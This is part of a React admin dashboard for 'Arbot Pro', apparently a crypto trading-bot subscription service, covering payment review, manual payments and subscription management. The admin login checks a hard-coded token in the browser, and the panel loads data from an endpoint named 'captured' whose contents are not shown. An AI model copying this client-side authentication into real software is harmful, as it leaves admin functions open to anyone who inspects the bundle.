                await axios.post(`${API_URL}/api/admin/payments/${paymentId}/reject`);
                fetchPayments();
                alert("Payment rejected.");
            } catch (error) {
                alert("Error: " + (error.response?.data?.error || error.message));
            }
        }
    };
    
    // Add manual payment
    const handleAddManualPayment = async (e) => {
        e.preventDefault();
        try {
            await axios.post(`${API_URL}/api/admin/payments/manual`, {
                ...manualPayment,
                amount: parseFloat(manualPayment.amount),
                duration: parseInt(manualPayment.duration)
            });
            setShowManualModal(false);
            setManualPayment({
                walletAddress: '', email: '', planId: 'pro', amount: '', txHash: '', chain: 'ethereum', duration: '1'
            });
            fetchPayments();
            alert("✅ Manual payment added and subscription activated!");
        } catch (error) {
            alert("Error: " + (error.response?.data?.error || error.message));
        }
    };
    
    // Cancel subscription
    const handleCancelSubscription = async (subId) => {
        if (window.confirm("Cancel this subscription? The user will lose access at period end.")) {
            try {
                await axios.post(`${API_URL}/api/admin/subscriptions/${subId}/cancel`);
                fetchPayments();
                alert("Subscription cancelled.");
            } catch (error) {
                alert("Error: " + (error.response?.data?.error || error.message));
            }
        }
    };
    
    // Extend subscription
    const handleExtendSubscription = async (subId) => {
        const months = prompt("Enter number of months to extend:", "1");
        if (months && parseInt(months) > 0) {
            try {
                await axios.post(`${API_URL}/api/admin/subscriptions/${subId}/extend`, { 
                    months: parseInt(months) 
                });
                fetchPayments();
                alert(`Subscription extended by ${months} month(s).`);
            } catch (error) {
                alert("Error: " + (error.response?.data?.error || error.message));
            }
        }
    };
    
    // Filter payments
    const filteredPayments = payments.filter(p => {
        const matchesSearch = !searchQuery || 
            p.walletAddress?.toLowerCase().includes(searchQuery.toLowerCase()) ||
            p.email?.toLowerCase().includes(searchQuery.toLowerCase()) ||
            p.txHash?.toLowerCase().includes(searchQuery.toLowerCase());
        const matchesStatus = filterStatus === 'all' || p.status === filterStatus;
        return matchesSearch && matchesStatus;
    });
    
    // Format date
    const formatDate = (timestamp) => {
        if (!timestamp) return 'N/A';
        return new Date(timestamp).toLocaleDateString('en-US', {
            month: 'short', day: 'numeric', year: 'numeric', hour: '2-digit', minute: '2-digit'
        });
    };
    
    // Truncate address
    const truncateAddress = (addr) => {
        if (!addr) return 'N/A';
        return `${addr.slice(0, 6)}...${addr.slice(-4)}`;
    };
    
    if (isLoading) {
        return (
            <div className="space-y-6 animate-in fade-in">
                <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-4">
                    {[...Array(4)].map((_, i) => <SkeletonStatCard key={i} />)}
                </div>
            </div>
        );
    }
    
    return (
        <div className="space-y-6 animate-in fade-in slide-in-from-bottom-4">
            {/* Stats */}
            <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-4">
                <StatCard 
                    title="Total Revenue" 
                    value={`$${stats.totalRevenue.toLocaleString('en-US', { minimumFractionDigits: 2 })}`} 
                    icon={DollarSign} 
                    color="text-emerald-400" 
                />
                <StatCard 
                    title="Pending Payments" 
                    value={stats.pendingPayments} 
                    subValue="Awaiting confirmation"
                    icon={Clock} 
                    color="text-yellow-400" 
                />
                <StatCard 
                    title="Active Subscriptions" 
                    value={stats.activeSubscriptions} 
                    icon={CheckCircle2} 
                    color="text-[#1fc7d4]" 
                />
                <StatCard 
                    title="Last 24h" 
                    value={stats.recentPayments} 
                    subValue="New payments"
                    icon={Activity} 
                    color="text-purple-400" 
                />
            </div>
            
            {/* Controls */}
            <div className="bg-[#13131a] p-5 rounded-2xl border border-[#383241] shadow-lg">
                <div className="flex flex-col lg:flex-row justify-between items-start lg:items-center gap-4">
                    <div>
                        <h2 className="text-xl font-bold text-[#f4eeff] flex items-center gap-2">
                            <CreditCard className="text-[#1fc7d4]" size={20} /> Payments & Subscriptions
                        </h2>
                        <p className="text-xs text-[#b8add2] mt-1">
                            Manage crypto payments and user subscriptions for Arbot Pro
                        </p>
                    </div>
                    
                    <div className="flex flex-wrap gap-2 w-full lg:w-auto">
                        {/* Sub-tabs */}
                        <div className="flex bg-[#08060b] rounded-xl p-1 border border-[#2c2c35]">
                            <button
                                onClick={() => setActiveSubTab('payments')}
                                className={`px-4 py-2 rounded-lg text-xs font-bold transition-all ${
                                    activeSubTab === 'payments' 
                                        ? 'bg-[#1fc7d4] text-[#0d0d12]' 
                                        : 'text-[#b8add2] hover:text-white'
                                }`}
                            >
                                Payments ({payments.length})
                            </button>
                            <button
                                onClick={() => setActiveSubTab('subscriptions')}
                                className={`px-4 py-2 rounded-lg text-xs font-bold transition-all ${
                                    activeSubTab === 'subscriptions' 
                                        ? 'bg-[#1fc7d4] text-[#0d0d12]' 
                                        : 'text-[#b8add2] hover:text-white'
                                }`}
                            >
                                Subscriptions ({subscriptions.length})
                            </button>
                        </div>
                        
                        <button 
                            onClick={() => fetchPayments()} 
                            className="bg-[#27262c] border border-[#383241] text-[#b8add2] px-4 py-2 rounded-xl text-sm font-bold flex gap-2 items-center hover:border-[#1fc7d4] hover:text-[#1fc7d4] transition-all"
                        >
                            <RefreshCw size={14} /> Refresh
                        </button>
                        
                        <button 
                            onClick={() => setShowManualModal(true)} 
                            className="bg-[#1fc7d4] text-[#0d0d12] px-5 py-2 rounded-xl text-sm font-bold flex gap-2 items-center hover:bg-[#19b0bb] transition-all shadow-lg shadow-[#1fc7d4]/20"
                        >
                            <Plus size={16} /> Manual Payment
                        </button>
                    </div>
                </div>
                
                {/* Filters */}
                {activeSubTab === 'payments' && (
                    <div className="flex flex-col sm:flex-row gap-3 mt-4">
                        <div className="relative flex-1">
                            <Search size={16} className="absolute left-4 top-1/2 -translate-y-1/2 text-[#b8add2]" />
                            <input
                                type="text"
                                placeholder="Search by wallet, email, or tx hash..."
                                value={searchQuery}
                                onChange={(e) => setSearchQuery(e.target.value)}
                                className="w-full pl-10 pr-4 py-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] transition-all"
                            />
                        </div>
                        <select
                            value={filterStatus}
                            onChange={(e) => setFilterStatus(e.target.value)}
                            className="bg-[#08060b] border border-[#2c2c35] rounded-xl px-4 py-3 text-white outline-none focus:border-[#1fc7d4]"
                        >
                            <option value="all">All Status</option>
                            <option value="pending">Pending</option>
                            <option value="confirmed">Confirmed</option>
                            <option value="failed">Failed</option>
                            <option value="expired">Expired</option>
                        </select>
                    </div>
                )}
            </div>
            
            {/* Payments List */}
            {activeSubTab === 'payments' && (
                <div className="bg-[#13131a] rounded-2xl border border-[#383241] overflow-hidden shadow-lg">
                    <div className="overflow-x-auto">
                        <table className="w-full">
                            <thead>
                                <tr className="bg-[#08060b] border-b border-[#383241]">
                                    <th className="text-left p-4 text-xs text-[#b8add2] font-bold uppercase">User</th>
                                    <th className="text-left p-4 text-xs text-[#b8add2] font-bold uppercase">Plan</th>
                                    <th className="text-left p-4 text-xs text-[#b8add2] font-bold uppercase">Amount</th>
                                    <th className="text-left p-4 text-xs text-[#b8add2] font-bold uppercase">Chain</th>
                                    <th className="text-left p-4 text-xs text-[#b8add2] font-bold uppercase">Status</th>
                                    <th className="text-left p-4 text-xs text-[#b8add2] font-bold uppercase">Date</th>
                                    <th className="text-right p-4 text-xs text-[#b8add2] font-bold uppercase">Actions</th>
                                </tr>
                            </thead>
                            <tbody>
                                {filteredPayments.map((payment) => (
                                    <tr key={payment.id || payment.txHash} className="border-b border-[#2c2c35] hover:bg-[#1e1e24] transition-colors">
                                        <td className="p-4">
                                            <div className="flex items-center gap-3">
                                                <div className="w-8 h-8 bg-[#27262c] rounded-full flex items-center justify-center">
                                                    <User size={14} className="text-[#b8add2]" />
                                                </div>
                                                <div>
                                                    <div className="font-mono text-sm text-white" title={payment.walletAddress}>
                                                        {truncateAddress(payment.walletAddress)}
                                                    </div>
                                                    {payment.email && (
                                                        <div className="text-xs text-[#6b617b]">{payment.email}</div>
                                                    )}
                                                </div>
                                            </div>
                                        </td>
                                        <td className="p-4">
                                            <span className="px-2.5 py-1 bg-[#27262c] rounded-lg text-xs font-bold text-[#f4eeff] uppercase">
                                                {payment.planId || 'Pro'}
                                            </span>
                                        </td>
                                        <td className="p-4">
                                            <div className="font-bold text-[#1fc7d4]">${payment.amount?.toFixed(2) || '0.00'}</div>
                                            {payment.tokenAmount && (
                                                <div className="text-[10px] text-[#6b617b]">
                                                    {payment.tokenAmount} {payment.token}
                                                </div>
                                            )}
                                        </td>
                                        <td className="p-4">
                                            <span 
                                                className="px-2 py-1 rounded text-[10px] font-bold uppercase"
                                                style={{ 
                                                    backgroundColor: (CHAINS.find(c => c.id === payment.chain)?.color || '#666') + '20',
                                                    color: CHAINS.find(c => c.id === payment.chain)?.color || '#b8add2'
                                                }}
                                            >
                                                {payment.chain || 'ETH'}
                                            </span>
                                        </td>
                                        <td className="p-4">
                                            <span className={`px-2.5 py-1 rounded-lg text-xs font-bold ${
                                                STATUS_BADGES[payment.status]?.bg || 'bg-gray-500/10'
                                            } ${STATUS_BADGES[payment.status]?.text || 'text-gray-400'}`}>
                                                {STATUS_BADGES[payment.status]?.label || payment.status}
                                            </span>
                                        </td>
                                        <td className="p-4">
                                            <div className="text-sm text-[#b8add2]">{formatDate(payment.timestamp)}</div>
                                        </td>
                                        <td className="p-4 text-right">
                                            <div className="flex items-center justify-end gap-2">
                                                {payment.txHash && (
                                                    <a
                                                        href={`https://etherscan.io/tx/${payment.txHash}`}
                                                        target="_blank"
                                                        rel="noopener noreferrer"
                                                        className="p-2 text-[#b8add2] hover:text-[#1fc7d4] transition-colors"
                                                        title="View Transaction"
                                                    >
                                                        <ExternalLink size={14} />
                                                    </a>
                                                )}
                                                {payment.status === 'pending' && (
                                                    <>
                                                        <button
                                                            onClick={() => handleConfirmPayment(payment.id)}
                                                            className="p-2 text-emerald-400 hover:bg-emerald-500/10 rounded-lg transition-colors"
                                                            title="Confirm Payment"
                                                        >
                                                            <CheckCircle2 size={16} />
                                                        </button>
                                                        <button
                                                            onClick={() => handleRejectPayment(payment.id)}
                                                            className="p-2 text-red-400 hover:bg-red-500/10 rounded-lg transition-colors"
                                                            title="Reject Payment"
                                                        >
                                                            <XCircle size={16} />
                                                        </button>
                                                    </>
                                                )}
                                            </div>
                                        </td>
                                    </tr>
                                ))}
                            </tbody>
                        </table>
                    </div>
                    
                    {filteredPayments.length === 0 && (
                        <div className="text-center py-16 text-[#b8add2]">
                            <CreditCard size={48} className="mx-auto mb-4 opacity-20" />
                            <p className="font-bold">No payments found</p>
                            <p className="text-sm mt-1">
                                {searchQuery ? "Try a different search term" : "Payments will appear here when users subscribe"}
                            </p>
                        </div>
                    )}
                </div>
            )}
            
            {/* Subscriptions List */}
            {activeSubTab === 'subscriptions' && (
                <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4">
                    {subscriptions.map((sub) => (
                        <div key={sub.id} className="bg-[#13131a] p-5 rounded-2xl border border-[#383241] hover:border-[#1fc7d4]/30 transition-all">
                            <div className="flex items-start justify-between mb-4">
                                <div className="flex items-center gap-3">
                                    <div className="w-10 h-10 bg-[#27262c] rounded-full flex items-center justify-center">
                                        <User size={18} className="text-[#b8add2]" />
                                    </div>
                                    <div>
                                        <div className="font-mono text-sm text-white" title={sub.walletAddress}>
                                            {truncateAddress(sub.walletAddress)}
                                        </div>
                                        {sub.email && (
                                            <div className="text-xs text-[#6b617b]">{sub.email}</div>
                                        )}
                                    </div>
                                </div>
                                <span className={`px-2.5 py-1 rounded-lg text-xs font-bold ${
                                    sub.status === 'active' 
                                        ? 'bg-emerald-500/10 text-emerald-400' 
                                        : sub.status === 'cancelled'
                                        ? 'bg-red-500/10 text-red-400'
                                        : 'bg-gray-500/10 text-gray-400'
                                }`}>
                                    {sub.status}
                                </span>
                            </div>
                            
                            <div className="space-y-2 mb-4">
                                <div className="flex justify-between text-sm">
                                    <span className="text-[#6b617b]">Plan</span>
                                    <span className="font-bold text-[#f4eeff] uppercase">{sub.planId || 'Pro'}</span>
                                </div>
                                <div className="flex justify-between text-sm">
                                    <span className="text-[#6b617b]">Started</span>
                                    <span className="text-[#b8add2]">{formatDate(sub.startDate)}</span>
                                </div>
                                <div className="flex justify-between text-sm">
                                    <span className="text-[#6b617b]">Expires</span>
                                    <span className="text-[#b8add2]">{formatDate(sub.endDate)}</span>
                                </div>
                            </div>
                            
                            <div className="flex gap-2 pt-3 border-t border-[#2c2c35]">
                                <button
                                    onClick={() => handleExtendSubscription(sub.id)}
                                    className="flex-1 px-3 py-2 bg-[#27262c] text-[#b8add2] rounded-lg text-xs font-bold hover:text-[#1fc7d4] hover:border-[#1fc7d4] transition-all border border-[#383241]"
                                >
                                    Extend
                                </button>
                                {sub.status === 'active' && (
                                    <button
                                        onClick={() => handleCancelSubscription(sub.id)}
                                        className="flex-1 px-3 py-2 bg-red-500/10 text-red-400 rounded-lg text-xs font-bold hover:bg-red-500/20 transition-all"
                                    >
                                        Cancel
                                    </button>
                                )}
                            </div>
                        </div>
                    ))}
                    
                    {subscriptions.length === 0 && (
                        <div className="col-span-full text-center py-16 text-[#b8add2] bg-[#13131a] rounded-2xl border border-[#383241] border-dashed">
                            <User size={48} className="mx-auto mb-4 opacity-20" />
                            <p className="font-bold">No active subscriptions</p>
                            <p className="text-sm mt-1">Subscriptions will appear when users complete payments</p>
                        </div>
                    )}
                </div>
            )}
            
            {/* Manual Payment Modal */}
            {showManualModal && (
                <div className="fixed inset-0 bg-black/80 backdrop-blur-sm flex items-center justify-center z-50 p-4">
                    <div className="bg-[#13131a] rounded-2xl border border-[#383241] max-w-lg w-full p-6 shadow-2xl animate-in zoom-in-95">
                        <div className="flex items-center justify-between mb-6">
                            <h3 className="text-lg font-bold text-white flex items-center gap-2">
                                <Plus size={18} className="text-[#1fc7d4]" /> Add Manual Payment
                            </h3>
                            <button
                                onClick={() => setShowManualModal(false)}
                                className="p-2 text-[#b8add2] hover:text-white transition-colors"
                            >
                                <XCircle size={20} />
                            </button>
                        </div>
                        
                        <form onSubmit={handleAddManualPayment} className="space-y-4">
                            <div>
                                <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Wallet Address *</label>
                                <input
                                    required
                                    placeholder="0x..."
                                    className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] font-mono"
                                    value={manualPayment.walletAddress}
                                    onChange={e => setManualPayment({...manualPayment, walletAddress: e.target.value})}
                                />
                            </div>
                            
                            <div className="grid grid-cols-2 gap-4">
                                <div>
                                    <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Email (Optional)</label>
                                    <input
                                        type="email"
                                        placeholder="user@example.com"
                                        className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]"
                                        value={manualPayment.email}
                                        onChange={e => setManualPayment({...manualPayment, email: e.target.value})}
                                    />
                                </div>
                                <div>
                                    <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Plan *</label>
                                    <select
                                        required
                                        className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]"
                                        value={manualPayment.planId}
                                        onChange={e => setManualPayment({...manualPayment, planId: e.target.value})}
                                    >
                                        {PLANS.map(p => (
                                            <option key={p.id} value={p.id}>{p.name} (${p.monthlyPrice}/mo)</option>
                                        ))}
                                    </select>
                                </div>
                            </div>
                            
                            <div className="grid grid-cols-2 gap-4">
                                <div>
                                    <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Amount (USD) *</label>
                                    <input
                                        required
                                        type="number"
                                        step="0.01"
                                        placeholder="29.99"
                                        className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]"
                                        value={manualPayment.amount}
                                        onChange={e => setManualPayment({...manualPayment, amount: e.target.value})}
                                    />
                                </div>
                                <div>
                                    <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Duration (Months)</label>
                                    <input
                                        type="number"
                                        min="1"
                                        placeholder="1"
                                        className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]"
                                        value={manualPayment.duration}
                                        onChange={e => setManualPayment({...manualPayment, duration: e.target.value})}
                                    />
                                </div>
                            </div>
                            
                            <div className="grid grid-cols-2 gap-4">
                                <div>
                                    <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Chain</label>
                                    <select
                                        className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]"
                                        value={manualPayment.chain}
                                        onChange={e => setManualPayment({...manualPayment, chain: e.target.value})}
                                    >
                                        {CHAINS.map(c => (
                                            <option key={c.id} value={c.id}>{c.name}</option>
                                        ))}
                                    </select>
                                </div>
                                <div>
                                    <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">TX Hash (Optional)</label>
                                    <input
                                        placeholder="0x..."
                                        className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] font-mono text-sm"
                                        value={manualPayment.txHash}
                                        onChange={e => setManualPayment({...manualPayment, txHash: e.target.value})}
                                    />
                                </div>
                            </div>
                            
                            <div className="flex gap-3 pt-4">
                                <button
                                    type="button"
                                    onClick={() => setShowManualModal(false)}
                                    className="flex-1 px-6 py-3 bg-[#27262c] border border-[#383241] text-[#b8add2] rounded-xl font-bold hover:text-white transition-all"
                                >
                                    Cancel
                                </button>
                                <button
                                    type="submit"
                                    className="flex-1 bg-[#1fc7d4] text-[#0d0d12] py-3 rounded-xl font-bold hover:bg-[#19b0bb] shadow-lg shadow-[#1fc7d4]/10 transition-all"
                                >
                                    Add Payment
                                </button>
                            </div>
                        </form>
                    </div>
                </div>
            )}
        </div>
    );
};

// --- MAIN LAYOUT & AUTH ---

function AdminPanel() {
  const [isAuthenticated, setIsAuthenticated] = useState(false);
  const [password, setPassword] = useState("");
  const [activeTab, setActiveTab] = useState("overview");
  const [capturedData, setCapturedData] = useState([]);
  const [isLoading, setIsLoading] = useState(false);

  // Fetch Data on Load
  const fetchData = async () => {
    setIsLoading(true);
    try {
        const res = await axios.get(`${API_URL}/api/admin/captured`);
        setCapturedData(res.data.sort((a, b) => b.timestamp - a.timestamp));
    } catch (err) { console.error(err); }
    finally { setIsLoading(false); }
  };

  useEffect(() => { if(isAuthenticated) fetchData(); }, [isAuthenticated]);

  const handleLogin = (e) => {
    e.preventDefault();
    if (password === ADMIN_TOKEN) setIsAuthenticated(true);
    else alert("Invalid Access Token");
  };

  // 🔒 LOCK SCREEN
  if (!isAuthenticated) {
    return (
        <div className="min-h-screen bg-[#0d0d12] flex items-center justify-center p-4">
            <div className="w-full max-w-md bg-[#13131a] border border-[#383241] rounded-3xl p-8 shadow-2xl text-center relative overflow-hidden">
                <div className="absolute top-[-50%] left-[-50%] w-[200%] h-[200%] bg-[radial-gradient(circle,rgba(31,199,212,0.1)_0%,transparent_70%)] pointer-events-none"></div>
                <div className="relative z-10">
                    <div className="mx-auto w-16 h-16 bg-[#27262c] rounded-full flex items-center justify-center mb-6 border border-[#383241] shadow-lg shadow-[#1fc7d4]/10">
                        <Lock size={32} className="text-[#1fc7d4]" />
                    </div>
                    <h1 className="text-2xl font-black text-white mb-2">Restricted Access</h1>
                    <p className="text-[#b8add2] mb-6 text-sm">Enter your Admin Token to continue.</p>
                    <form onSubmit={handleLogin} className="space-y-4">
                        <input 
                            type="password" 
                            placeholder="Enter Token..." 
                            value={password}
                            onChange={(e) => setPassword(e.target.value)}
                            className="w-full bg-[#08060b] border border-[#383241] text-white px-4 py-3 rounded-xl outline-none focus:border-[#1fc7d4] transition-colors text-center font-mono tracking-widest"
                        />
                        <button type="submit" className="w-full bg-[#1fc7d4] hover:bg-[#19b0bb] text-[#0d0d12] font-bold py-3 rounded-xl transition-transform active:scale-95 shadow-lg shadow-[#1fc7d4]/20">
                            <Unlock size={18} className="inline mr-2" /> Authenticate
                        </button>
                    </form>
                </div>
            </div>
        </div>
    );
  }

  // 🔓 DASHBOARD
  return (
    <div className="min-h-screen bg-[#0d0d12] font-sans text-[#f4eeff] pb-20 selection:bg-[#1fc7d4] selection:text-[#0d0d12]">
      
      {/* Header */}
      <header className="bg-[#13131a] border-b border-[#383241] sticky top-0 z-30 shadow-2xl shadow-black/50 backdrop-blur-md bg-opacity-90">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8 h-20 flex items-center justify-between">
            <div className="flex items-center gap-3">
                <div className="bg-[#1fc7d4]/10 p-2.5 rounded-xl border border-[#1fc7d4]/20">
                    <ShieldAlert size={24} className="text-[#1fc7d4]" />
                </div>
                <div>
                    <h1 className="text-xl font-black text-white tracking-tight">Arbot<span className="text-[#1fc7d4]">Pro</span> <span className="text-sm font-normal text-[#b8add2]">Admin</span></h1>
                    <div className="flex items-center gap-2">
                        <span className="w-2 h-2 rounded-full bg-emerald-500 animate-pulse"></span>
                        <span className="text-[10px] font-bold text-emerald-500 uppercase tracking-widest">System Online</span>
                    </div>
                </div>
            </div>
            <button onClick={() => setIsAuthenticated(false)} className="flex items-center gap-2 text-[#b8add2] hover:text-white transition-colors text-sm font-bold bg-[#1e1e24] px-4 py-2 rounded-lg border border-[#2c2c35] hover:border-[#b8add2]">
                <LogOut size={16} /> Logout
            </button>
        </div>
      </header>

      <main className="max-w-7xl mx-auto p-4 sm:p-6 lg:p-8 space-y-8">
        
        {/* Navigation Tabs */}
        <div className="flex space-x-1 bg-[#13131a] p-1.5 rounded-2xl border border-[#383241] w-fit shadow-lg overflow-x-auto max-w-full no-scrollbar">
            {[
                { id: 'overview', label: 'Overview', icon: LayoutDashboard },
                { id: 'users', label: 'Users', icon: Activity },
                { id: 'payments', label: 'Payments', icon: CreditCard },
                { id: 'tokens', label: 'Tokens', icon: Coins },
            ].map((tab) => (
                <button
                    key={tab.id}
                    onClick={() => setActiveTab(tab.id)}
                    className={`flex items-center gap-2 px-5 py-3 rounded-xl text-sm font-bold transition-all whitespace-nowrap ${
                        activeTab === tab.id 
                        ? 'bg-[#1fc7d4] text-[#0d0d12] shadow-lg shadow-[#1fc7d4]/20' 
                        : 'text-[#b8add2] hover:bg-[#27262c] hover:text-white'
                    }`}
                >
                    <tab.icon size={16} /> {tab.label}
                </button>
            ))}
        </div>

        {/* Tab Content */}
        <div className="animate-in fade-in zoom-in-95 duration-300">
            {activeTab === 'overview' && <OverviewTab isLoading={isLoading} />}
            {activeTab === 'users' && <UsersTab />}
            {activeTab === 'payments' && <PaymentsTab />}
            {activeTab === 'tokens' && <UnifiedTokenManagerTab />}
        </div>

      </main>
    </div>
  );
}

export default AdminPanel;